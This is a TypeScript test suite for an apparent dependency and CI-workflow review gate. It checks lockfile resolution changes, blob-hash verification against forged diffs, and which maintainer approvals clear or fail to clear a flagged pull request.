    expect(rules({ "pnpm-lock.yaml": [base, pnpm({ debugMs: "2.1.2", importerMs: "2.0.0", msVersions: ["2.0.0", "2.1.2"] })] })).toEqual([["SC018", "review"]]);
    // A real bump of ms 2.1.2 to 2.1.3 moves both edges and is explained by the bump.
    const bumped = analyze({ "pnpm-lock.yaml": [base, pnpm({ debugMs: "2.1.3", importerMs: "2.1.3", msVersions: ["2.0.0", "2.1.3"] })] });
    expect(bumped.findings.map((f) => f.rule)).toEqual(["SC020"]);
  });
});

describe("resolution changes from removals, moves, and peers", () => {
  const pkg = (name: string, version: string, extra: Record<string, unknown> = {}) => ({
    version,
    resolved: `https://registry.npmjs.org/${name}/-/${name}-${version}.tgz`,
    integrity: `sha512-${name}${version}`,
    ...extra,
  });
  const npm = (packages: Record<string, unknown>) =>
    `${JSON.stringify({ name: "app", version: "1.0.0", lockfileVersion: 3, requires: true, packages: { "": { name: "app", version: "1.0.0", dependencies: { a: "^1.0.0", x: "^2.0.0" } }, ...packages } }, null, 2)}\n`;
  const a = pkg("a", "1.0.0", { dependencies: { x: "^1.0.0" } });

  test("npm removal that moves a dependent to another copy needs review, a bump-explained dedupe doesn't", () => {
    const base = npm({ "node_modules/a": a, "node_modules/a/node_modules/x": pkg("x", "1.0.0"), "node_modules/x": pkg("x", "2.0.0") });
    // Dropping a's nested x@1 makes a resolve the hoisted x@2. No bump explains it.
    const dropped = npm({ "node_modules/a": a, "node_modules/x": pkg("x", "2.0.0") });
    expect(rules({ "package-lock.json": [base, dropped] })).toContainEqual(["SC018", "review"]);
    // Bumping the hoisted x 1.0.0 -> 1.0.1 and deduping a's nested 1.0.0 onto it is explained by the bump.
    const lone = (hoisted: string, nested: boolean) =>
      `${JSON.stringify({ name: "app", version: "1.0.0", lockfileVersion: 3, requires: true, packages: { "": { name: "app", version: "1.0.0", dependencies: { a: "^1.0.0", x: "^1.0.0" } }, "node_modules/a": a, ...(nested ? { "node_modules/a/node_modules/x": pkg("x", "1.0.0") } : {}), "node_modules/x": pkg("x", hoisted) } }, null, 2)}\n`;
    expect(rules({ "package-lock.json": [lone("1.0.0", true), lone("1.0.1", false)] })).not.toContainEqual(["SC018", "review"]);
    // Hoisting a's only copy keeps every dependent on the same artifact.
    const nestedOnly = (hoisted: boolean) =>
      `${JSON.stringify({ name: "app", version: "1.0.0", lockfileVersion: 3, requires: true, packages: { "": { name: "app", version: "1.0.0", dependencies: { a: "^1.0.0" } }, "node_modules/a": a, [hoisted ? "node_modules/x" : "node_modules/a/node_modules/x"]: pkg("x", "1.0.0") } }, null, 2)}\n`;
    expect(rules({ "package-lock.json": [nestedOnly(false), nestedOnly(true)] })).toEqual([]);
  });

  test("a bumped package keeps its resolution while its range stays, and identical copies can merge", () => {
    const p = (v: string) => pkg("p", v, { dependencies: { x: "^1.0.0" } });
    const lock = (pv: string, nested: boolean) => npm({ "node_modules/a": a, "node_modules/p": p(pv), ...(nested ? { "node_modules/p/node_modules/x": pkg("x", "1.0.0") } : {}), "node_modules/x": pkg("x", "2.0.0") });
    // p 1.0.0 -> 1.0.1 still asks for x ^1.0.0 but loses its nested copy and now gets x@2.
    expect(rules({ "package-lock.json": [lock("1.0.0", true), lock("1.0.1", false)] })).toContainEqual(["SC018", "review"]);
    // Two identical nested copies hoisted into one keep every dependent on the same artifact.
    const b = pkg("b", "1.0.0", { dependencies: { x: "^1.0.0" } });
    const two = (hoisted: boolean) =>
      `${JSON.stringify({ name: "app", version: "1.0.0", lockfileVersion: 3, requires: true, packages: { "": { name: "app", version: "1.0.0", dependencies: { a: "^1.0.0", b: "^1.0.0" } }, "node_modules/a": a, "node_modules/b": b, ...(hoisted ? { "node_modules/x": pkg("x", "1.0.0") } : { "node_modules/a/node_modules/x": pkg("x", "1.0.0"), "node_modules/b/node_modules/x": pkg("x", "1.0.0") }) } }, null, 2)}\n`;
    expect(rules({ "package-lock.json": [two(false), two(true)] })).toEqual([]);
  });

  test("a switch to another copy needs equivalent dependencies, and a dedupe needs the bump's exact integrity", () => {
    const x = pkg("x", "1.0.0", { dependencies: { y: "^1.0.0" } });
    const wrap = (packages: Record<string, unknown>) =>
      `${JSON.stringify({ name: "app", version: "1.0.0", lockfileVersion: 3, requires: true, packages: { "": { name: "app", version: "1.0.0", dependencies: { a: "^1.0.0", x: "^1.0.0" } }, ...packages } }, null, 2)}\n`;
    // a moves from its own x (which gets y@1) to the hoisted x, an identical tarball whose y is y@2.
    const before = wrap({ "node_modules/a": a, "node_modules/a/node_modules/x": x, "node_modules/a/node_modules/y": pkg("y", "1.0.0"), "node_modules/x": x, "node_modules/y": pkg("y", "2.0.0") });
    const after = wrap({ "node_modules/a": a, "node_modules/x": x, "node_modules/y": pkg("y", "2.0.0") });
    expect(rules({ "package-lock.json": [before, after] })).toContainEqual(["SC018", "review"]);
    // A nested copy at the bump's from version but with a different tarball isn't explained by the bump.
    const lone = (hoisted: string, nested: Record<string, unknown> | null) =>
      `${JSON.stringify({ name: "app", version: "1.0.0", lockfileVersion: 3, requires: true, packages: { "": { name: "app", version: "1.0.0", dependencies: { a: "^1.0.0", x: "^1.0.0" } }, "node_modules/a": a, ...(nested ? { "node_modules/a/node_modules/x": nested } : {}), "node_modules/x": pkg("x", hoisted) } }, null, 2)}\n`;
    expect(rules({ "package-lock.json": [lone("1.0.0", { ...pkg("x", "1.0.0"), integrity: "sha512-other" }), lone("1.0.1", null)] })).toContainEqual(["SC018", "review"]);
  });

  test("npm nesting an old copy for a pinned consumer isn't a new package", () => {
    const c = pkg("c", "1.0.0", { dependencies: { x: "1.0.0" } });
    const wrap = (packages: Record<string, unknown>) =>
      `${JSON.stringify({ name: "app", version: "1.0.0", lockfileVersion: 3, requires: true, packages: { "": { name: "app", version: "1.0.0", dependencies: { c: "^1.0.0", x: "^1.0.0" } }, "node_modules/c": c, ...packages } }, null, 2)}\n`;
    const before = wrap({ "node_modules/x": pkg("x", "1.0.0") });
    const after = wrap({ "node_modules/x": pkg("x", "1.0.1"), "node_modules/c/node_modules/x": pkg("x", "1.0.0") });
    // SC020 only says this test supplies no package diff for the x bump. No SC015 and no SC018.
    expect(rules({ "package-lock.json": [before, after] })).toEqual([["SC020", "review"]]);
  });

  test("a Bun workspace keeps the copy nested under its package name", () => {
    const lock = (nested: boolean) =>
      `${JSON.stringify({
        lockfileVersion: 1,
        workspaces: { "": { name: "app", dependencies: { w: "workspace:*" } }, "packages/w": { name: "w", dependencies: { x: "^1.0.0" } } },
        packages: { w: ["w@workspace:packages/w"], x: ["x@2.0.0", "", {}, "sha512-x2"], ...(nested ? { "w/x": ["x@1.0.0", "", {}, "sha512-x1"] } : {}) },
      }, null, 2)}\n`;
    expect(rules({ "bun.lock": [lock(true), lock(false)] })).toContainEqual(["SC018", "review"]);
  });

  test("a keyed lockfile can't drop a package something still depends on", () => {
    const debug = `debug@^4.3.4:\n  version "4.3.4"\n  resolved "https://registry.yarnpkg.com/debug/-/debug-4.3.4.tgz#x"\n  integrity sha512-d\n  dependencies:\n    ms "^2.1.2"\n`;
    const msEntry = `\nms@^2.1.2:\n  version "2.1.2"\n  resolved "https://registry.yarnpkg.com/ms/-/ms-2.1.2.tgz#x"\n  integrity sha512-m\n`;
    expect(rules({ "yarn.lock": [`${debug}${msEntry}`, debug] })).toContainEqual(["SC018", "review"]);
    // Dropping a descriptor nobody uses anymore is fine, even though the package name is still in use.
    const other = (v: string, range: string) =>
      `other@^1.0.0:\n  version "${v}"\n  resolved "https://registry.yarnpkg.com/other/-/other-${v}.tgz#x"\n  integrity sha512-o${v}\n  dependencies:\n    ms "${range}"\n`;
    const caret = `\nms@^2.1.2:\n  version "2.1.3"\n  resolved "https://registry.yarnpkg.com/ms/-/ms-2.1.3.tgz#x"\n  integrity sha512-m3\n`;
    const tilde = `\nms@~2.1.2:\n  version "2.1.2"\n  resolved "https://registry.yarnpkg.com/ms/-/ms-2.1.2.tgz#x"\n  integrity sha512-m2\n`;
    const unused = rules({ "yarn.lock": [`${debug}${other("1.0.0", "~2.1.2")}${caret}${tilde}`, `${debug}${other("1.0.1", "^2.1.2")}${caret}`] });
    expect(unused).not.toContainEqual(["SC018", "review"]);
  });

  test("pnpm bumps keep their peer bindings, and the importer locator has to exist", () => {
    const lock = (x: string, peer: string, importerPeer = peer) =>
      [
        "lockfileVersion: '9.0'",
        "importers:",
        "  .:",
        "    dependencies:",
        "      react:",
        "        specifier: ^18.0.0",
        "        version: 18.0.0",
        "      x:",
        "        specifier: ^1.0.0",
        `        version: ${x}(react@${importerPeer})`,
        "packages:",
        ...["17.0.0", "18.0.0"].flatMap((r) => [`  react@${r}:`, `    resolution: {integrity: sha512-r${r}}`]),
        `  x@${x}:`,
        `    resolution: {integrity: sha512-x${x}}`,
        "    peerDependencies:",
        "      react: '*'",
        "snapshots:",
        ...["17.0.0", "18.0.0"].map((r) => `  react@${r}: {}`),
        `  x@${x}(react@${peer}):`,
        "    dependencies:",
        `      react: ${peer}`,
        "",
      ].join("\n");
    const base = lock("1.0.0", "18.0.0");
    expect(rules({ "pnpm-lock.yaml": [base, lock("1.0.1", "18.0.0")] })).not.toContainEqual(["SC018", "review"]);
    expect(rules({ "pnpm-lock.yaml": [base, lock("1.0.1", "17.0.0")] })).toContainEqual(["SC018", "review"]);
    expect(rules({ "pnpm-lock.yaml": [base, lock("1.0.0", "18.0.0", "17.0.0")] })).toContainEqual(["SC018", "review"]);
    // In pnpm 9 a packages entry without its install snapshot doesn't satisfy the importer.
    const plain = (snapshot: boolean) =>
      ["lockfileVersion: '9.0'", "importers:", "  .:", "    dependencies:", "      x:", "        specifier: ^1.0.0", "        version: 1.0.0", "packages:", "  x@1.0.0:", "    resolution: {integrity: sha512-x}", "snapshots:", ...(snapshot ? ["  x@1.0.0: {}"] : []), ""].join("\n");
    expect(lockModel("pnpm-lock.yaml", plain(true)).issues).toEqual([]);
    expect(lockModel("pnpm-lock.yaml", plain(false)).issues).toContain("importer . x@1.0.0 has no snapshot");
  });

  test("pnpm workspace overrides, peer-suffix churn, and 2-to-1 deduplication do not fire SC018", () => {
    // 1. Top-level overrides in pnpm-lock.yaml explain importer specifier differences vs package.json.
    const pnpmWithOverride = (tsVer: string, tsRange: string, extraPeer = "") =>
      [
        "lockfileVersion: '9.0'",
        "overrides:",
        "  react: ^19.2.8",
        "importers:",
        "  desktop:",
        "    dependencies:",
        "      react:",
        "        specifier: ^19.2.8",
        "        version: 19.2.8",
        "      typescript:",
        `        specifier: ${tsRange}`,
        `        version: ${tsVer}${extraPeer}`,
        "packages:",
        "  react@19.2.8:",
        "    resolution: {integrity: sha512-react}",
        "  supports-color@7.2.0:",
        "    resolution: {integrity: sha512-sc}",
        "  debug@4.3.4:",
        "    resolution: {integrity: sha512-dbg}",
        `  typescript@${tsVer}:`,
        `    resolution: {integrity: sha512-ts${tsVer}}`,
        "snapshots:",
        "  react@19.2.8: {}",
        "  supports-color@7.2.0: {}",
        `  debug@4.3.4${extraPeer}:`,
        "    dependencies:",
        `      react: 19.2.8${extraPeer}`,
        `  typescript@${tsVer}${extraPeer}: {}`,
        "",
      ].join("\n");
    const overridden = analyze({
      "desktop/package.json": [PKG({ react: "^19.3.1", typescript: "~5.9.3" }), PKG({ react: "^19.3.1", typescript: "~5.9.4" })],
      "pnpm-lock.yaml": [pnpmWithOverride("5.9.3", "~5.9.3", ""), pnpmWithOverride("5.9.4", "~5.9.4", "(supports-color@7.2.0)")],
    });
    expect(overridden.findings.filter((f) => f.rule === "SC018")).toEqual([]);
    expect(overridden.bumps.filter((b) => b.source === "lockfile").map((b) => [b.name, b.from, b.to])).toEqual([["typescript", "5.9.3", "5.9.4"]]);

    // Changing overrides itself still triggers SC018.
    const mutatedOverride = pnpmWithOverride("5.9.4", "~5.9.4").replace("react: ^19.2.8", "react: ^19.0.0");
    expect(
      rules({
        "desktop/package.json": [PKG({ react: "^19.3.1", typescript: "~5.9.3" }), PKG({ react: "^19.3.1", typescript: "~5.9.4" })],
        "pnpm-lock.yaml": [pnpmWithOverride("5.9.3", "~5.9.3"), mutatedOverride],
      }),
    ).toContainEqual(["SC018", "review"]);

    // 2. Deduplicating 2 old pnpm entries into 1 new entry pairs both versions cleanly.
    const dedupeBefore = [
      "lockfileVersion: '9.0'",
      "importers:",
      "  .:",
      "    dependencies:",
      "      postcss:",
      "        specifier: ^8.5.0",
      "        version: 8.5.33",
      "packages:",
      "  postcss@8.5.33:",
      "    resolution: {integrity: sha512-p}",
      "  source-map-js@1.2.1:",
      "    resolution: {integrity: sha512-sm1}",
      "  source-map-js@1.2.2:",
      "    resolution: {integrity: sha512-sm2}",
      "snapshots:",
      "  postcss@8.5.33:",
      "    dependencies:",
      "      source-map-js: 1.2.1",
      "  source-map-js@1.2.1: {}",
      "  source-map-js@1.2.2: {}",
      "",
    ].join("\n");
    const dedupeAfter = [
      "lockfileVersion: '9.0'",
      "importers:",
      "  .:",
      "    dependencies:",
      "      postcss:",
      "        specifier: ^8.5.0",
      "        version: 8.5.33",
      "packages:",
      "  postcss@8.5.33:",
      "    resolution: {integrity: sha512-p}",
      "  source-map-js@1.2.4:",
      "    resolution: {integrity: sha512-sm4}",
      "snapshots:",
      "  postcss@8.5.33:",
      "    dependencies:",
      "      source-map-js: 1.2.4",
      "  source-map-js@1.2.4: {}",
      "",
    ].join("\n");
    const deduped = analyze({ "pnpm-lock.yaml": [dedupeBefore, dedupeAfter] });
    expect(deduped.findings.filter((f) => f.rule === "SC018")).toEqual([]);
    expect(deduped.bumps.map((b) => [b.name, b.from, b.to])).toEqual([
      ["source-map-js", "1.2.1", "1.2.4"],
      ["source-map-js", "1.2.2", "1.2.4"],
    ]);
  });
});

describe("bump normalization", () => {
  test("a bump never rewrites another package or a longer version", () => {
    const pkg = (name: string, version: string) => ({ version, resolved: `https://registry.npmjs.org/${name}/-/${name}-${version}.tgz`, integrity: `sha512-${name}${version}` });
    const lock = (demoVersion: string, otherDep: string) =>
      npmLock(
        { demo: "^1.0.0", user: "^1.0.0" },
        { demo: pkg("demo", demoVersion), "other-demo": pkg("other-demo", "1.0.0"), user: { ...pkg("user", "1.0.0"), dependencies: { x: otherDep } } },
      );
    // demo 1.0.0 -> 1.0.1 must not excuse a change to a reference naming other-demo.
    expect(rules({ "package-lock.json": [lock("1.0.0", "other-demo@1.0.0"), lock("1.0.1", "other-demo@1.0.1")] })).toContainEqual(["SC018", "review"]);
    expect(rules({ "package-lock.json": [lock("1.0.0", "demo@1.0.00"), lock("1.0.1", "demo@1.0.10")] })).toContainEqual(["SC018", "review"]);
  });
});

describe("paths and evidence", () => {
  test("a file renamed into a workflow path is judged as new there", () => {
    const evil = workflow({ permissions: "permissions: write-all" });
    // A pure rename has no blob ids in git's output, so it can't be verified and floors at review.
    expect(rules({ "docs/example.yml": [evil, null], ".github/workflows/x.yml": [null, evil] })).toContainEqual(["SC021", "review"]);
    // A rename with an edit carries blob ids, and the old path's contents don't count as the baseline.
    const edited = analyze({ "docs/example.yml": [evil, null], ".github/workflows/x.yml": [null, `${evil}# moved\n`] });
    expect(edited.files.map((f) => f.status)).toEqual(["renamed"]);
    expect(edited.findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC004", "deny"]);
  });

  test("a bun.lockb inside a package is a binary, not a lockfile", () => {
    const pkg = ["diff --git a/node_modules/x/bun.lockb b/node_modules/x/bun.lockb", "new file mode 100644", "Binary files /dev/null and b/node_modules/x/bun.lockb differ", ""].join("\n");
    expect(analyzeDiff(parseUnifiedDiff(pkg, "package")).findings.map((f) => [f.rule, f.severity])).toEqual([["SC008", "deny"]]);
  });

  test("lockfile bumps need verified evidence at the lockfile's integrity", () => {
    const { diff, blobs } = wholeFileChange({
      "package-lock.json": [npmLock({ ms: "^2.1.2" }, { ms: ms("2.1.2") }), npmLock({ ms: "^2.1.2" }, { ms: ms("2.1.3") })],
    });
    const pkgDiff = [
      "diff --git a/node_modules/ms/package.json b/node_modules/ms/package.json",
      "--- a/node_modules/ms/package.json",
      "+++ b/node_modules/ms/package.json",
      "@@ -1,1 +1,1 @@",
      '-  "version": "2.1.2",',
      '+  "version": "2.1.3",',
      "",
    ].join("\n");
    const files = [...parseUnifiedDiff(diff), ...parseUnifiedDiff(pkgDiff, "package")];
    const record = { name: "ms", from: "2.1.2", to: "2.1.3", fromIntegrity: "sha512-2.1.2", toIntegrity: "sha512-2.1.3" };
    const run = (evidence: (typeof record)[] | null) => analyzeDiff(files, { blobs, evidence }).findings.map((f) => f.rule);
    expect(run(null)).toEqual([]);
    expect(run([record])).toEqual([]);
    expect(run([])).toEqual(["SC020"]);
    expect(run([{ ...record, toIntegrity: "sha512-other" }])).toEqual(["SC020"]);
  });

  test("revision binding rejects blobs that aren't the named path at the named commit", () => {
    const repo = mkdtempSync(join(tmpdir(), "sc-bind-"));
    const git = (...args: string[]) => {
      const r = spawnSync("git", ["-C", repo, "-c", "commit.gpgsign=false", "-c", "user.name=t", "-c", "user.email=t@t.example", ...args], { encoding: "utf8" });
      expect(r.status).toBe(0);
      return r.stdout.trim();
    };
    git("init", "-q");
    mkdirSync(join(repo, ".github/workflows"), { recursive: true });
    writeFileSync(join(repo, ".github/workflows/ci.yml"), workflow());
    writeFileSync(join(repo, "other.yml"), workflow({ permissions: "permissions: {}" }));
    git("add", "-A");
    git("commit", "-q", "-m", "a");
    const base = git("rev-parse", "HEAD");
    writeFileSync(join(repo, ".github/workflows/ci.yml"), workflow({ permissions: "permissions: write-all" }));
    git("commit", "-qam", "b");
    const head = git("rev-parse", "HEAD");
    const diff = git("diff", "--full-index", base, head);
    const bind = gitRevisionBinding(repo, base, head);
    const real = parseUnifiedDiff(diff);
    expect(bind(real[0]!)).toBeNull();
    // Swap the old blob for a different file's blob: the bytes hash fine, but it isn't that path.
    const otherBlob = git("rev-parse", `${base}:other.yml`);
    const forged = parseUnifiedDiff(diff.replace(/^index [0-9a-f]+\.\./m, `index ${otherBlob}..`));
    expect(bind(forged[0]!)).toContain("old blob is not");
    // An "added" record for a path that exists at the base is rejected too.
    const added = parseUnifiedDiff(diff.replace(/^index [0-9a-f]+\.\./m, `index ${"0".repeat(40)}..`));
    expect(bind(added[0]!)).toContain("old blob is not");
    // A base that doesn't resolve can't confirm the old side is absent.
    expect(gitRevisionBinding(repo, "f".repeat(40), head)(added[0]!)).toContain("does not resolve");
    const report = analyzeDiff(forged, { blobs: gitBlobSource(repo), verifyFile: bind });
    expect(report.findings.map((f) => f.rule)).toContain("SC021");
  });
});

describe("blob loading", () => {
  test("a blob that doesn't hash to its id, or a diff without ids, is unverified", () => {
    const { diff, blobs } = wholeFileChange({ [WF]: [workflow(), workflow({ permissions: "permissions: write-all" })] });
    const lying: BlobSource = { label: "lying", read: (hash) => (blobs.read(hash) === null ? null : new TextEncoder().encode("permissions: {}\n")) };
    const files = parseUnifiedDiff(diff);
    expect(loadSnapshot(files[0]!, lying)).toMatchObject({ ok: false });
    // The line rules still run as a backstop next to the review floor.
    expect(new Set(analyzeDiff(files, { blobs: lying }).findings.map((f) => f.rule))).toEqual(new Set(["SC021", "SC004"]));
    const noIndex = parseUnifiedDiff(fileDiff(WF, [], ["# comment"]));
    expect(analyzeDiff(noIndex, { blobs }).findings.map((f) => f.rule)).toEqual(["SC021"]);
    expect(analyzeDiff(noIndex, { requireStructure: true }).findings.map((f) => f.rule)).toEqual(["SC021"]);
    expect(gitBlobHash(new TextEncoder().encode(""))).toBe("e69de29bb2d1d6434b8b29ae775ad8c2e48c5391");
  });
});

describe("maintainer approval", () => {
  const head = "a".repeat(40);
  const review = (login: string, state: string, extra: Record<string, unknown> = {}) => ({
    user: { login, type: "User" },
    state,
    commit_id: head,
    author_association: "OWNER",
    ...extra,
  });

  test("only a maintainer's latest approval of the analyzed head counts", () => {
    expect(findMaintainerApproval([review("alice", "APPROVED")], { headSha: head })?.login).toBe("alice");
    expect(findMaintainerApproval([review("alice", "APPROVED", { commit_id: "b".repeat(40) })], { headSha: head })).toBeNull();
    expect(findMaintainerApproval([review("alice", "APPROVED"), review("alice", "DISMISSED")], { headSha: head })).toBeNull();
    expect(findMaintainerApproval([review("alice", "APPROVED"), review("alice", "COMMENTED")], { headSha: head })?.login).toBe("alice");
    expect(findMaintainerApproval([review("alice", "APPROVED"), review("bob", "CHANGES_REQUESTED")], { headSha: head })).toBeNull();
    expect(findMaintainerApproval([review("dependabot[bot]", "APPROVED")], { headSha: head })).toBeNull();
    expect(findMaintainerApproval([review("alice", "APPROVED")], { headSha: head, prAuthor: "Alice" })).toBeNull();
    const outside = review("carol", "APPROVED", { author_association: "COLLABORATOR" });
    expect(findMaintainerApproval([outside], { headSha: head })).toBeNull();
    expect(findMaintainerApproval([outside], { headSha: head, maintainers: ["carol"] })?.login).toBe("carol");
    // An organization member isn't a maintainer unless the repository grants write.
    const member = review("dave", "APPROVED", { author_association: "MEMBER" });
    expect(findMaintainerApproval([member], { headSha: head })).toBeNull();
    expect(findMaintainerApproval([member], { headSha: head, permissions: { dave: "read" } })).toBeNull();
    expect(findMaintainerApproval([member], { headSha: head, permissions: { Dave: "write" } })?.login).toBe("dave");
    // A change request blocks unless the requester is known to lack write access.
    const approve = review("alice", "APPROVED");
    const request = review("erin", "CHANGES_REQUESTED", { author_association: "CONTRIBUTOR" });
    expect(findMaintainerApproval([approve, request], { headSha: head })).toBeNull();
    expect(findMaintainerApproval([approve, request], { headSha: head, permissions: { erin: "read" } })?.login).toBe("alice");
    expect(findMaintainerApproval([approve, review("bot[bot]", "CHANGES_REQUESTED")], { headSha: head })?.login).toBe("alice");
    // Logins that match Object.prototype keys read only own permissions, and an unknown one still blocks.
    for (const login of ["constructor", "toString", "__proto__"]) {
      const odd = review(login, "CHANGES_REQUESTED", { author_association: "CONTRIBUTOR" });
      expect(findMaintainerApproval([approve, odd], { headSha: head, permissions: {} })).toBeNull();
      expect(findMaintainerApproval([approve, odd], { headSha: head, permissions: JSON.parse(`{"${login}":"read"}`) })?.login).toBe("alice");
    }
    expect(() => findMaintainerApproval({},{ headSha: head })).toThrow(ApprovalInputError);
    expect(() => findMaintainerApproval([], { headSha: "abc" })).toThrow(ApprovalInputError);
  });

  test("an approval clears human-review but never block-and-escalate", async () => {
    const approval = { login: "alice", association: "MEMBER", commitId: head };
    const { diff, blobs } = wholeFileChange({ "package.json": [PKG({ ms: "^2.1.2" }), PKG({ ms: "^2.1.2", evil: "^1.0.0" })] });
    const review = await runGate({ diffs: [diff], runner: createHeuristicStubRunner(), mode: "stub", blobs, approval });
    expect([review.decision, review.exitCode, review.clearedBy?.login]).toEqual(["human-review", 0, "alice"]);
    expect(review.reasons).toContain("maintainer:approved:alice");

    const denied = wholeFileChange({ [WF]: [workflow(), workflow({ permissions: "permissions: write-all" })] });
    const block = await runGate({ diffs: [denied.diff], runner: createHeuristicStubRunner(), mode: "stub", blobs: denied.blobs, approval });
    expect([block.decision, block.exitCode, block.clearedBy]).toEqual(["block-and-escalate", 2, null]);
  });
});
